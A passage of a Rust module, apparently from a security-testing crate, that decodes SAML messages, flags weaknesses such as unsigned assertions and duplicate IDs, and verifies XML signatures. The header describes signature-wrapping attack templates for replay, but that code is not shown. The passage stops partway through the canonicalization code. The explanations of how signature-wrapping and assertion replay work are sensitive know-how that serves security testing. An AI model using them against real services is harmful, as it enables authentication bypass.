//! SAML 2.0 inspection, signature verification and signature-wrapping
//! templates.
//!
//! Pure and I/O-free like the rest of this crate: everything here decodes,
//! parses, analyses or builds bytes. The engine is what puts a replayed
//! message on the wire, always through the scope-checked connector.
//!
//! What this module does:
//!
//! * [`decode_message`] / [`encode_post`] / [`encode_redirect`] — the two
//!   SAML web bindings. POST carries base64 of the raw XML; Redirect carries
//!   base64 of the *raw-DEFLATE* compressed XML (RFC 1951, no zlib header).
//!
//! * [`inspect`] — parse the XML, work out what kind of message it is, list
//!   its signatures and assertions, and raise the static security issues an
//!   analyst looks for (unsigned response/assertion, the signature-wrapping
//!   surface, weak digest/signature algorithms, missing validity window or
//!   audience restriction, and so on).
//!
//! * [`verify`] — *real* XML-DSig verification, not best-effort: exclusive
//!   XML canonicalization ([`exc_c14n`]) of each signed element (with the
//!   enveloped-signature transform applied) and of `SignedInfo`, the
//!   reference digests (SHA-1 / SHA-256) and the RSA signature
//!   (RSA-SHA1 / RSA-SHA256) checked against a caller-supplied public key or
//!   the certificate embedded in the signature.
//!
//! * [`xsw_templates`] — XML Signature Wrapping attack variants built from a
//!   signed document, for the analyst to replay against a service provider.
//!
//! Exclusive c14n here resolves each element's and attribute's prefix through
//! the parsed document's in-scope namespaces (one prefix per namespace URI,
//! which holds for essentially all real identity-provider output); it does
//! not implement an `InclusiveNamespaces` `PrefixList`. Both limits are noted
//! where they bite.

use crate::AuthError;
use base64::Engine as _;
use base64::engine::general_purpose::STANDARD as B64;
use flate2::Compression;
use flate2::read::DeflateDecoder;
use flate2::write::DeflateEncoder;
use rsa::pkcs8::DecodePublicKey;
use rsa::sha2::{Digest as RsaDigest, Sha256 as RsaSha256};
use rsa::{Pkcs1v15Sign, PublicKey};
use serde::{Deserialize, Serialize};
use std::io::{Read as _, Write as _};

/// The XML namespace URIs SAML and XML-DSig use.
pub const NS_PROTOCOL: &str = "urn:oasis:names:tc:SAML:2.0:protocol";
pub const NS_ASSERTION: &str = "urn:oasis:names:tc:SAML:2.0:assertion";
pub const NS_DSIG: &str = "http://www.w3.org/2000/09/xmldsig#";

/// Algorithm URIs.
const ALG_EXC_C14N: &str = "http://www.w3.org/2001/10/xml-exc-c14n#";
const ALG_EXC_C14N_COMMENTS: &str = "http://www.w3.org/2001/10/xml-exc-c14n#WithComments";
const ALG_ENVELOPED: &str = "http://www.w3.org/2000/09/xmldsig#enveloped-signature";
const ALG_SHA1: &str = "http://www.w3.org/2000/09/xmldsig#sha1";
const ALG_SHA256: &str = "http://www.w3.org/2001/04/xmlenc#sha256";
const ALG_SHA512: &str = "http://www.w3.org/2001/04/xmlenc#sha512";
const ALG_RSA_SHA1: &str = "http://www.w3.org/2000/09/xmldsig#rsa-sha1";
const ALG_RSA_SHA256: &str = "http://www.w3.org/2001/04/xmldsig-more#rsa-sha256";
const ALG_RSA_SHA512: &str = "http://www.w3.org/2001/04/xmldsig-more#rsa-sha512";
const ALG_C14N_INCLUSIVE: &str = "http://www.w3.org/TR/2001/REC-xml-c14n-20010315";

// ---------------------------------------------------------------------------
// Bindings: decode and encode
// ---------------------------------------------------------------------------

/// Which SAML web binding a message came over.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Binding {
    /// HTTP-POST: base64 of the raw XML.
    Post,
    /// HTTP-Redirect: base64 of raw-DEFLATE compressed XML.
    Redirect,
}

/// A decoded SAML message.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Decoded {
    /// The XML text.
    pub xml: String,
    /// How it was encoded.
    pub binding: Binding,
}

/// Decode a `SAMLRequest` / `SAMLResponse` value. Tries the POST binding
/// (plain base64) first; if that is not valid XML, tries the Redirect binding
/// (base64 then raw DEFLATE). Leading/trailing ASCII whitespace is ignored.
pub fn decode_message(value: &str) -> Result<Decoded, AuthError> {
    let trimmed = value.trim();
    let bytes = B64
        .decode(trimmed.as_bytes())
        .map_err(|e| AuthError::Base64(e.to_string()))?;

    // POST binding: the base64 already holds the XML.
    if let Ok(xml) = std::str::from_utf8(&bytes)
        && looks_like_xml(xml)
    {
        return Ok(Decoded {
            xml: xml.to_string(),
            binding: Binding::Post,
        });
    }

    // Redirect binding: inflate raw DEFLATE (bounded).
    let mut dec = DeflateDecoder::new(&bytes[..]);
    let mut out = Vec::new();
    let mut buf = [0u8; 8192];
    loop {
        match dec.read(&mut buf) {
            Ok(0) => break,
            Ok(n) => {
                out.extend_from_slice(&buf[..n]);
                if out.len() > MAX_XML {
                    return Err(AuthError::Input("inflated SAML message too large".into()));
                }
            }
            Err(e) => return Err(AuthError::Input(format!("deflate: {e}"))),
        }
    }
    let xml = String::from_utf8(out)
        .map_err(|_| AuthError::Input("decoded SAML message is not UTF-8".into()))?;
    if !looks_like_xml(&xml) {
        return Err(AuthError::Input(
            "decoded data is neither XML (POST) nor DEFLATE-compressed XML (Redirect)".into(),
        ));
    }
    Ok(Decoded {
        xml,
        binding: Binding::Redirect,
    })
}

/// A sane ceiling on a decoded SAML message, so a tiny compressed blob can
/// never inflate without bound.
const MAX_XML: usize = 8 * 1024 * 1024;

fn looks_like_xml(s: &str) -> bool {
    s.trim_start().starts_with('<')
}

/// Encode XML for the HTTP-POST binding (base64 of the raw bytes).
pub fn encode_post(xml: &[u8]) -> String {
    B64.encode(xml)
}

/// Encode XML for the HTTP-Redirect binding (base64 of raw-DEFLATE bytes).
/// The result still needs URL-encoding before it goes in a query string.
pub fn encode_redirect(xml: &[u8]) -> Result<String, AuthError> {
    let mut enc = DeflateEncoder::new(Vec::new(), Compression::best());
    enc.write_all(xml)
        .and_then(|_| enc.finish())
        .map(|raw| B64.encode(raw))
        .map_err(|e| AuthError::Input(format!("deflate: {e}")))
}

// ---------------------------------------------------------------------------
// Inspection
// ---------------------------------------------------------------------------

/// How serious an inspection finding is.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
}

/// A static inspection finding.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Issue {
    /// Stable id, e.g. `saml/unsigned-response`.
    pub id: String,
    pub severity: Severity,
    pub title: String,
    pub detail: String,
}

impl Issue {
    fn new(id: &str, severity: Severity, title: &str, detail: impl Into<String>) -> Self {
        Issue {
            id: id.to_string(),
            severity,
            title: title.to_string(),
            detail: detail.into(),
        }
    }
}

/// What kind of SAML message this is.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SamlKind {
    Response,
    AuthnRequest,
    LogoutRequest,
    LogoutResponse,
    ArtifactResolve,
    Assertion,
    Unknown,
}

/// One `<ds:Reference>` inside a signature.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RefInfo {
    /// The `URI` attribute (`#id` or empty for the whole document).
    pub uri: String,
    /// The digest algorithm URI.
    pub digest_alg: String,
    /// The transform algorithm URIs, in order.
    pub transforms: Vec<String>,
    /// Whether an enveloped-signature transform is present.
    pub enveloped: bool,
}

/// One `<ds:Signature>` found in the document.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SignatureInfo {
    /// Local name of the element the signature is a child of (what it covers).
    pub over_element: String,
    /// The `ID` of the element each reference points at, if a single local one.
    pub signed_ids: Vec<String>,
    /// Canonicalization method URI for `SignedInfo`.
    pub c14n_alg: String,
    /// Signature method URI.
    pub signature_alg: String,
    pub references: Vec<RefInfo>,
    /// Whether an `<ds:X509Certificate>` is embedded.
    pub has_embedded_cert: bool,
}

/// One assertion in a response.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AssertionInfo {
    pub id: Option<String>,
    pub issuer: Option<String>,
    pub subject: Option<String>,
    pub not_before: Option<String>,
    pub not_on_or_after: Option<String>,
    pub audiences: Vec<String>,
    /// Whether this assertion carries its own signature.
    pub signed: bool,
}

/// The result of [`inspect`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SamlDoc {
    pub kind: SamlKind,
    pub id: Option<String>,
    pub issuer: Option<String>,
    pub destination: Option<String>,
    pub in_response_to: Option<String>,
    pub status: Option<String>,
    pub assertions: Vec<AssertionInfo>,
    pub signatures: Vec<SignatureInfo>,
    pub issues: Vec<Issue>,
}

/// Parse and statically inspect a SAML message.
pub fn inspect(xml: &str) -> Result<SamlDoc, AuthError> {
    let doc = roxmltree::Document::parse(xml).map_err(|e| AuthError::Input(format!("xml: {e}")))?;
    let root = doc.root_element();
    let kind = kind_of(&root);

    let signatures = collect_signatures(&doc);
    let assertions = collect_assertions(&doc);

    let mut d = SamlDoc {
        kind,
        id: root.attribute("ID").map(str::to_string),
        issuer: child_text(&root, NS_ASSERTION, "Issuer"),
        destination: root.attribute("Destination").map(str::to_string),
        in_response_to: root.attribute("InResponseTo").map(str::to_string),
        status: status_code(&root),
        assertions,
        signatures,
        issues: Vec::new(),
    };
    d.issues = raise_issues(&doc, &d);
    Ok(d)
}

fn kind_of(root: &roxmltree::Node) -> SamlKind {
    let name = root.tag_name().name();
    let ns = root.tag_name().namespace();
    match (ns, name) {
        (Some(NS_PROTOCOL), "Response") => SamlKind::Response,
        (Some(NS_PROTOCOL), "AuthnRequest") => SamlKind::AuthnRequest,
        (Some(NS_PROTOCOL), "LogoutRequest") => SamlKind::LogoutRequest,
        (Some(NS_PROTOCOL), "LogoutResponse") => SamlKind::LogoutResponse,
        (Some(NS_PROTOCOL), "ArtifactResolve") => SamlKind::ArtifactResolve,
        (Some(NS_ASSERTION), "Assertion") => SamlKind::Assertion,
        _ => SamlKind::Unknown,
    }
}

fn status_code<'a>(root: &roxmltree::Node<'a, 'a>) -> Option<String> {
    let status = root
        .children()
        .find(|n| n.is_element() && n.tag_name().name() == "Status")?;
    let code = status
        .children()
        .find(|n| n.is_element() && n.tag_name().name() == "StatusCode")?;
    code.attribute("Value").map(|v| {
        // Keep the short tail of the URN (e.g. "Success").
        v.rsplit(':').next().unwrap_or(v).to_string()
    })
}

fn child_text(node: &roxmltree::Node, ns: &str, local: &str) -> Option<String> {
    node.children()
        .find(|n| {
            n.is_element() && n.tag_name().namespace() == Some(ns) && n.tag_name().name() == local
        })
        .and_then(|n| n.text())
        .map(|t| t.trim().to_string())
        .filter(|s| !s.is_empty())
}

fn collect_signatures(doc: &roxmltree::Document) -> Vec<SignatureInfo> {
    doc.descendants()
        .filter(|n| is_dsig(n, "Signature"))
        .map(|sig| {
            let parent = sig.parent_element();
            let over = parent
                .map(|p| p.tag_name().name().to_string())
                .unwrap_or_default();
            let signed_info = child(&sig, "SignedInfo");
            let c14n_alg = signed_info
                .as_ref()
                .and_then(|si| child(si, "CanonicalizationMethod"))
                .and_then(|m| m.attribute("Algorithm").map(str::to_string))
                .unwrap_or_default();
            let signature_alg = signed_info
                .as_ref()
                .and_then(|si| child(si, "SignatureMethod"))
                .and_then(|m| m.attribute("Algorithm").map(str::to_string))
                .unwrap_or_default();
            let references: Vec<RefInfo> = signed_info
                .as_ref()
                .map(|si| {
                    si.children()
                        .filter(|n| is_dsig(n, "Reference"))
                        .map(|r| ref_info(&r))
                        .collect()
                })
                .unwrap_or_default();
            let signed_ids = refs_local_ids(&references);
            let has_embedded_cert = sig.descendants().any(|n| is_dsig(&n, "X509Certificate"));
            SignatureInfo {
                over_element: over,
                signed_ids,
                c14n_alg,
                signature_alg,
                references,
                has_embedded_cert,
            }
        })
        .collect()
}

fn ref_info(r: &roxmltree::Node) -> RefInfo {
    let transforms: Vec<String> = child(r, "Transforms")
        .map(|t| {
            t.children()
                .filter(|n| is_dsig(n, "Transform"))
                .filter_map(|n| n.attribute("Algorithm").map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    RefInfo {
        uri: r.attribute("URI").unwrap_or_default().to_string(),
        digest_alg: child(r, "DigestMethod")
            .and_then(|m| m.attribute("Algorithm").map(str::to_string))
            .unwrap_or_default(),
        enveloped: transforms.iter().any(|t| t == ALG_ENVELOPED),
        transforms,
    }
}

fn refs_local_ids(refs: &[RefInfo]) -> Vec<String> {
    refs.iter()
        .filter_map(|r| r.uri.strip_prefix('#').map(str::to_string))
        .collect()
}

fn collect_assertions(doc: &roxmltree::Document) -> Vec<AssertionInfo> {
    doc.descendants()
        .filter(|n| {
            n.is_element()
                && n.tag_name().namespace() == Some(NS_ASSERTION)
                && n.tag_name().name() == "Assertion"
        })
        .map(|a| {
            let conditions = a
                .children()
                .find(|n| n.is_element() && n.tag_name().name() == "Conditions");
            let audiences = conditions
                .map(|c| {
                    c.descendants()
                        .filter(|n| n.is_element() && n.tag_name().name() == "Audience")
                        .filter_map(|n| n.text().map(|t| t.trim().to_string()))
                        .filter(|s| !s.is_empty())
                        .collect()
                })
                .unwrap_or_default();
            let subject = a
                .children()
                .find(|n| n.is_element() && n.tag_name().name() == "Subject")
                .and_then(|s| {
                    s.children()
                        .find(|n| n.is_element() && n.tag_name().name() == "NameID")
                })
                .and_then(|n| n.text())
                .map(|t| t.trim().to_string())
                .filter(|s| !s.is_empty());
            let signed = a.children().any(|n| is_dsig(&n, "Signature"));
            AssertionInfo {
                id: a.attribute("ID").map(str::to_string),
                issuer: child_text(&a, NS_ASSERTION, "Issuer"),
                subject,
                not_before: conditions.and_then(|c| c.attribute("NotBefore").map(str::to_string)),
                not_on_or_after: conditions
                    .and_then(|c| c.attribute("NotOnOrAfter").map(str::to_string)),
                audiences,
                signed,
            }
        })
        .collect()
}

fn raise_issues(doc: &roxmltree::Document, d: &SamlDoc) -> Vec<Issue> {
    let mut issues = Vec::new();
    let root = doc.root_element();

    // Signing coverage.
    let response_signed = root.children().any(|n| is_dsig(&n, "Signature"));
    if d.kind == SamlKind::Response {
        if !response_signed && d.assertions.iter().all(|a| !a.signed) {
            issues.push(Issue::new(
                "saml/unsigned",
                Severity::High,
                "Response and assertions are unsigned",
                "Nothing in this Response is signed, so a service provider that trusts it has no way to tell the IdP's message from a forged one.",
            ));
        } else {
            for (i, a) in d.assertions.iter().enumerate() {
                if !a.signed && !response_signed {
                    issues.push(Issue::new(
                        "saml/unsigned-assertion",
                        Severity::High,
                        "Assertion is not signed",
                        format!(
                            "Assertion {} (id {}) carries no signature; if the SP checks only the Response signature an attacker may be able to swap the assertion.",
                            i + 1,
                            a.id.as_deref().unwrap_or("?")
                        ),
                    ));
                }
            }
        }
        // Signature-wrapping surface: a signature plus more than one element
        // sharing a signed ID, or an assertion sitting next to the signed one.
        if (response_signed || d.assertions.iter().any(|a| a.signed)) && d.assertions.len() > 1 {
            issues.push(Issue::new(
                "saml/xsw-surface",
                Severity::Medium,
                "Multiple assertions with a signature present",
                "The Response has more than one assertion while a signature is present. Signature-wrapping (XSW) attacks move the signed assertion aside and add an unsigned forged one; verify the SP binds the signature to the assertion it actually consumes.",
            ));
        }
    }

    // Duplicate IDs: the classic XSW enabler.
    let ids = all_ids(doc);
    for id in dup_ids(&ids) {
        issues.push(Issue::new(
            "saml/duplicate-id",
            Severity::High,
            "Duplicate ID attribute",
            format!(
                "The ID {id:?} appears on more than one element. Reference resolution becomes ambiguous and this is the core of many signature-wrapping bypasses."
            ),
        ));
    }

    // Per-signature algorithm and reference checks.
    for sig in &d.signatures {
        algorithm_issues(sig, &mut issues);
        if sig.references.iter().any(|r| r.uri.is_empty()) {
            issues.push(Issue::new(
                "saml/whole-doc-reference",
                Severity::Low,
                "Signature references the whole document",
                "A Reference with an empty URI signs the whole document; make sure the SP still pins which assertion it trusts.",
            ));
        }
        if !sig.references.iter().any(|r| r.enveloped) {
            issues.push(Issue::new(
                "saml/no-enveloped-transform",
                Severity::Low,
                "No enveloped-signature transform",
                "None of this signature's references apply the enveloped-signature transform; that is unusual for enveloped SAML signatures.",
            ));
        }
    }

    // Validity window and audience on assertions.
    for a in &d.assertions {
        if a.not_before.is_none() && a.not_on_or_after.is_none() {
            issues.push(Issue::new(
                "saml/no-conditions",
                Severity::Medium,
                "Assertion has no validity window",
                format!(
                    "Assertion {} has no NotBefore/NotOnOrAfter; a captured assertion could be replayed indefinitely.",
                    a.id.as_deref().unwrap_or("?")
                ),
            ));
        }
        if a.audiences.is_empty() {
            issues.push(Issue::new(
                "saml/no-audience",
                Severity::Medium,
                "Assertion has no AudienceRestriction",
                format!(
                    "Assertion {} does not restrict its audience; an assertion minted for one SP could be replayed at another.",
                    a.id.as_deref().unwrap_or("?")
                ),
            ));
        }
    }

    issues
}

fn algorithm_issues(sig: &SignatureInfo, issues: &mut Vec<Issue>) {
    if sig.signature_alg == ALG_RSA_SHA1 {
        issues.push(Issue::new(
            "saml/weak-signature-alg",
            Severity::Medium,
            "RSA-SHA1 signature",
            "The signature uses RSA-SHA1. SHA-1 is deprecated for signatures; prefer RSA-SHA256 or stronger.",
        ));
    }
    for r in &sig.references {
        if r.digest_alg == ALG_SHA1 {
            issues.push(Issue::new(
                "saml/weak-digest-alg",
                Severity::Low,
                "SHA-1 reference digest",
                "A reference digests with SHA-1; prefer SHA-256 or stronger.",
            ));
        }
    }
    if sig.c14n_alg == ALG_C14N_INCLUSIVE {
        issues.push(Issue::new(
            "saml/inclusive-c14n",
            Severity::Info,
            "Inclusive canonicalization",
            "SignedInfo uses inclusive c14n rather than exclusive c14n; this is legal but exclusive c14n is the SAML norm.",
        ));
    }
}

fn all_ids(doc: &roxmltree::Document) -> Vec<String> {
    doc.descendants()
        .filter(|n| n.is_element())
        .filter_map(|n| n.attribute("ID").map(str::to_string))
        .collect()
}

fn dup_ids(ids: &[String]) -> Vec<String> {
    let mut seen = std::collections::BTreeMap::new();
    for id in ids {
        *seen.entry(id.clone()).or_insert(0usize) += 1;
    }
    seen.into_iter()
        .filter(|(_, n)| *n > 1)
        .map(|(id, _)| id)
        .collect()
}

// ---------------------------------------------------------------------------
// Signature verification
// ---------------------------------------------------------------------------

/// A key to verify a SAML signature with.
#[derive(Debug, Clone)]
pub enum VerifyKey {
    /// An RSA public key.
    Rsa(Box<PublicKey>),
    /// Use the certificate embedded in each signature. This proves only that
    /// whoever holds *some* key signed the message; the caller must still
    /// check the certificate is the IdP's.
    Embedded,
}

/// The outcome of verifying one signature.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SigVerify {
    /// Local name of the element the signature covers.
    pub over_element: String,
    /// Whether every reference digest and the signature value checked out.
    pub verified: bool,
    /// Per-reference digest results (URI, matched).
    pub references: Vec<(String, bool)>,
    /// Whether the signature value over SignedInfo matched.
    pub signature_value_ok: bool,
    /// Whether the embedded certificate was used (vs a supplied key).
    pub used_embedded_cert: bool,
    /// Anything that went wrong or is worth noting.
    pub problems: Vec<String>,
}

/// The outcome of [`verify`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct VerifyReport {
    /// True only if there is at least one signature and every one verified.
    pub verified: bool,
    pub signatures: Vec<SigVerify>,
}

/// Verify every `<ds:Signature>` in the document.
pub fn verify(xml: &str, key: &VerifyKey) -> Result<VerifyReport, AuthError> {
    let doc = roxmltree::Document::parse(xml).map_err(|e| AuthError::Input(format!("xml: {e}")))?;
    let sig_nodes: Vec<_> = doc
        .descendants()
        .filter(|n| is_dsig(n, "Signature"))
        .collect();
    if sig_nodes.is_empty() {
        return Ok(VerifyReport {
            verified: false,
            signatures: Vec::new(),
        });
    }
    let mut out = Vec::new();
    for sig in &sig_nodes {
        out.push(verify_one(&doc, sig, key));
    }
    Ok(VerifyReport {
        verified: out.iter().all(|s| s.verified),
        signatures: out,
    })
}

fn verify_one(doc: &roxmltree::Document, sig: &roxmltree::Node, key: &VerifyKey) -> SigVerify {
    let over_element = sig
        .parent_element()
        .map(|p| p.tag_name().name().to_string())
        .unwrap_or_default();
    let mut problems = Vec::new();
    let mut references = Vec::new();
    let mut used_embedded_cert = false;

    let signed_info = match child(sig, "SignedInfo") {
        Some(si) => si,
        None => {
            problems.push("no SignedInfo".into());
            return SigVerify {
                over_element,
                verified: false,
                references,
                signature_value_ok: false,
                used_embedded_cert,
                problems,
            };
        }
    };

    // Check each reference's digest.
    let mut all_refs_ok = true;
    for r in signed_info.children().filter(|n| is_dsig(n, "Reference")) {
        let uri = r.attribute("URI").unwrap_or_default().to_string();
        let digest_alg = child(&r, "DigestMethod")
            .and_then(|m| m.attribute("Algorithm"))
            .unwrap_or_default()
            .to_string();
        let want = child(&r, "DigestValue")
            .and_then(|n| n.text())
            .map(|t| t.split_whitespace().collect::<String>())
            .unwrap_or_default();
        match reference_digest(doc, sig, &r, &uri, &digest_alg) {
            Ok(got) => {
                let ok = ct_eq_str(&got, &want);
                if !ok {
                    all_refs_ok = false;
                    problems.push(format!("reference {uri} digest mismatch"));
                }
                references.push((uri, ok));
            }
            Err(e) => {
                all_refs_ok = false;
                problems.push(format!("reference {uri}: {e}"));
                references.push((uri, false));
            }
        }
    }

    // Canonicalize SignedInfo and check the signature value.
    let signature_value_ok = match check_signature_value(sig, &signed_info, key) {
        Ok((ok, embedded)) => {
            used_embedded_cert = embedded;
            if !ok {
                problems.push("SignatureValue did not verify".into());
            }
            ok
        }
        Err(e) => {
            problems.push(format!("signature value: {e}"));
            false
        }
    };

    SigVerify {
        over_element,
        verified: all_refs_ok && signature_value_ok && !references.is_empty(),
        references,
        signature_value_ok,
        used_embedded_cert,
        problems,
    }
}

/// Resolve a reference, apply its transforms and return the base64 digest.
fn reference_digest(
    doc: &roxmltree::Document,
    sig: &roxmltree::Node,
    reference: &roxmltree::Node,
    uri: &str,
    digest_alg: &str,
) -> Result<String, AuthError> {
    // Resolve the referenced element.
    let target = if uri.is_empty() {
        doc.root_element()
    } else if let Some(id) = uri.strip_prefix('#') {
        element_by_id(doc, id)
            .ok_or_else(|| AuthError::Input(format!("no element with ID {id:?}")))?
    } else {
        return Err(AuthError::Unsupported(format!(
            "external reference URI {uri:?} not supported"
        )));
    };

    // Which signature to strip (enveloped-signature transform).
    let transforms: Vec<&str> = child(reference, "Transforms")
        .map(|t| {
            t.children()
                .filter(|n| is_dsig(n, "Transform"))
                .filter_map(|n| n.attribute("Algorithm"))
                .collect()
        })
        .unwrap_or_default();
    let enveloped = transforms.contains(&ALG_ENVELOPED);
    let with_comments = transforms.contains(&ALG_EXC_C14N_COMMENTS);
    let inclusive_prefixes = inclusive_prefix_list(reference);
    if transforms.iter().any(|t| !is_known_transform(t)) {
        return Err(AuthError::Unsupported(format!(
            "unsupported transform in {transforms:?}"
        )));
    }

    let excluded = if enveloped { Some(sig.id()) } else { None };
    let canon = exc_c14n(&target, excluded, with_comments, &inclusive_prefixes);
    let digest = match digest_alg {
        ALG_SHA1 => B64.encode(sha1(&canon)),
        ALG_SHA256 => B64.encode(RsaSha256::digest(&canon)),
        ALG_SHA512 => B64.encode(sha2::Sha512::digest(&canon)),
        other => return Err(AuthError::Unsupported(format!("digest {other}"))),
    };
    Ok(digest)
}

fn check_signature_value(
    sig: &roxmltree::Node,
    signed_info: &roxmltree::Node,
    key: &VerifyKey,
) -> Result<(bool, bool), AuthError> {
    let sig_alg = child(signed_info, "SignatureMethod")
        .and_then(|m| m.attribute("Algorithm"))
        .ok_or_else(|| AuthError::Input("no SignatureMethod".into()))?;
    let c14n_alg = child(signed_info, "CanonicalizationMethod")
        .and_then(|m| m.attribute("Algorithm"))
        .unwrap_or(ALG_EXC_C14N);
    let with_comments = c14n_alg == ALG_EXC_C14N_COMMENTS;
    if c14n_alg != ALG_EXC_C14N && c14n_alg != ALG_EXC_C14N_COMMENTS {
        return Err(AuthError::Unsupported(format!(
            "SignedInfo canonicalization {c14n_alg}"
        )));
    }
    let c14n_prefixes = inclusive_prefix_list_of(
        &child(signed_info, "CanonicalizationMethod").unwrap_or(*signed_info),
    );
    let canon = exc_c14n(signed_info, None, with_comments, &c14n_prefixes);

    let sig_value = child(sig, "SignatureValue")
        .and_then(|n| n.text())
        .map(|t| t.split_whitespace().collect::<String>())
        .ok_or_else(|| AuthError::Input("no SignatureValue".into()))?;
    let sig_bytes = B64
        .decode(sig_value.as_bytes())
        .map_err(|e| AuthError::Base64(e.to_string()))?;

    // Choose the key.
    let (pk, embedded) = match key {
        VerifyKey::Rsa(pk) => ((**pk).clone(), false),
        VerifyKey::Embedded => {
            let der = embedded_cert_der(sig)
                .ok_or_else(|| AuthError::Key("no embedded X509Certificate".into()))?;
            (rsa_public_from_cert_der(&der)?, true)
        }
    };

    let ok = rsa_verify(&pk, sig_alg, &canon, &sig_bytes)?;
    Ok((ok, embedded))
}

fn rsa_verify(pk: &PublicKey, alg: &str, msg: &[u8], sig: &[u8]) -> Result<bool, AuthError> {
    let ok = match alg {
        ALG_RSA_SHA1 => pk
            .verify(Pkcs1v15Sign::new_unprefixed(), &sha1_digest_info(msg), sig)
            .is_ok(),
        ALG_RSA_SHA256 => pk
            .verify(
                Pkcs1v15Sign::new::<RsaSha256>(),
                &RsaSha256::digest(msg),
                sig,
            )
            .is_ok(),
        ALG_RSA_SHA512 => pk
            .verify(
                Pkcs1v15Sign::new::<rsa::sha2::Sha512>(),
                &rsa::sha2::Sha512::digest(msg),
                sig,
            )
            .is_ok(),
        other => {
            return Err(AuthError::Unsupported(format!(
                "signature algorithm {other}"
            )));
        }
    };
    Ok(ok)
}

/// SHA-1 DigestInfo for RSASSA-PKCS1-v1_5: the fixed ASN.1 prefix followed by
/// the 20-byte hash, passed to `new_unprefixed` (SHA-1 is not an
/// `AssociatedOid` in the `rsa` crate, so we build the DigestInfo ourselves).
fn sha1_digest_info(msg: &[u8]) -> Vec<u8> {
    const PREFIX: [u8; 15] = [
        0x30, 0x21, 0x30, 0x09, 0x06, 0x05, 0x2b, 0x0e, 0x03, 0x02, 0x1a, 0x05, 0x00, 0x04, 0x14,
    ];
    let mut v = PREFIX.to_vec();
    v.extend_from_slice(&sha1(msg));
    v
}

fn embedded_cert_der(sig: &roxmltree::Node) -> Option<Vec<u8>> {
    let cert = sig.descendants().find(|n| is_dsig(n, "X509Certificate"))?;
    let b64: String = cert.text()?.split_whitespace().collect();
    B64.decode(b64.as_bytes()).ok()
}

// ---------------------------------------------------------------------------
// Exclusive XML canonicalization (xml-exc-c14n, no comments by default)
// ---------------------------------------------------------------------------

/// Canonicalize `node`'s subtree with exclusive c14n. `excluded`, if set, is a
/// node (and its subtree) to omit — the enveloped signature. `with_comments`
/// keeps comment nodes. `inclusive_prefixes` is the `InclusiveNamespaces`
/// `PrefixList`: prefixes always emitted as if visibly utilized (rarely used
/// in SAML; an empty list is the common case).
pub fn exc_c14n(
    node: &roxmltree::Node,
    excluded: Option<roxmltree::NodeId>,
    with_comments: bool,
    inclusive_prefixes: &[String],
) -> Vec<u8> {
    let mut buf = Vec::new();
    // The output namespace context: prefix ("" = default) -> uri currently
    // rendered in an output ancestor.
    let rendered: Vec<(String, String)> = Vec::new();
    write_element(
        node,
        &rendered,
        excluded,
        with_comments,
        inclusive_prefixes,
        &mut buf,
    );
    buf
}

#[allow(clippy::too_many_arguments)]
fn write_element(
    el: &roxmltree::Node,
    rendered: &[(String, String)],
    excluded: Option<roxmltree::NodeId>,
    with_comments: bool,
    inclusive_prefixes: &[String],
    buf: &mut Vec<u8>,
) {
    let el_prefix = prefix_of(el);
    let el_qname = qname(el, &el_prefix);

    buf.push(b'<');
    buf.extend_from_slice(el_qname.as_bytes());

    // --- namespace axis ---
    // Visibly utilized prefixes: the element's own prefix, plus the prefixes
    // of its namespaced attributes, plus any in the inclusive prefix list.
    let mut want: Vec<(String, String)> = Vec::new();
    let add_prefix = |prefix: String, uri: String, want: &mut Vec<(String, String)>| {
        if !want.iter().any(|(p, _)| *p == prefix) {
            want.push((prefix, uri));
        }
    };

    // Element's own namespace.
    match el.tag_name().namespace() {
        Some(uri) => add_prefix(el_prefix.clone(), uri.to_string(), &mut want),
        None => {
            // No namespace: the default namespace is utilized as empty.
            add_prefix(String::new(), String::new(), &mut want);
        }
    }
    // Attribute prefixes (unprefixed attributes utilize no namespace).
    for a in el.attributes() {
        if let Some(uri) = a.namespace() {
            let p = el.lookup_prefix(uri).unwrap_or("").to_string();
            if !p.is_empty() {
                add_prefix(p, uri.to_string(), &mut want);
            }
        }
    }
    // Inclusive-namespace prefix list: treat each as visibly utilized.
    for p in inclusive_prefixes {
        let uri = el.lookup_namespace_uri(Some(p)).unwrap_or("");
        if !uri.is_empty() {
            add_prefix(p.clone(), uri.to_string(), &mut want);
        } else if p == "#default"
            && let Some(uri) = el.lookup_namespace_uri(None)
        {
            add_prefix(String::new(), uri.to_string(), &mut want);
        }
    }

    // Decide which to actually render: those not already rendered with the
    // same uri in an output ancestor. The empty-default case only renders
    // xmlns="" when an ancestor had a non-empty default.
    let mut to_render: Vec<(String, String)> = Vec::new();
    for (p, uri) in &want {
        let already = rendered.iter().find(|(rp, _)| rp == p);
        if p.is_empty() && uri.is_empty() {
            // Dangling default: emit xmlns="" only to cancel a non-empty one.
            if let Some((_, ruri)) = already
                && !ruri.is_empty()
            {
                to_render.push((String::new(), String::new()));
            }
            continue;
        }
        match already {
            Some((_, ruri)) if ruri == uri => {}
            _ => to_render.push((p.clone(), uri.clone())),
        }
    }
    // Namespace nodes sort with the default namespace first, then by prefix.
    to_render.sort_by(|(a, _), (b, _)| a.cmp(b));

    // New output context for children.
    let mut child_ctx = rendered.to_vec();
    for (p, uri) in &to_render {
        if p.is_empty() {
            if uri.is_empty() {
                buf.extend_from_slice(b" xmlns=\"\"");
            } else {
                buf.extend_from_slice(b" xmlns=\"");
                escape_attr(uri, buf);
                buf.push(b'"');
            }
        } else {
            buf.extend_from_slice(b" xmlns:");
            buf.extend_from_slice(p.as_bytes());
